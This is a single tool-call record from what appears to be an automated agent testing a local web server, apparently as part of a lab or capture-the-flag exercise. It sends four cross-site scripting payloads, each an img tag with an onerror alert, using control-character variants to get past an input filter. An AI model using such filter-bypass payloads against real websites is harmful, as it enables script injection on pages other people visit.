# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":4096,"max-requests":8,"url":"http://127.0.0.1:33079/page{{params(q)}}","variables":{"q":["?name=%3Cimg/src=x/onerror=alert('XSS')%0C//","?name=%3Cimg/src=x/onerror=alert('XSS')%0D//","?name=%3Cimg/src=x/onerror=alert('XSS')//%0C","?name=%3Cimg/src=x/onerror=alert('XSS')%0B//"]}},"identifier":"http_control_char_variants"}
```

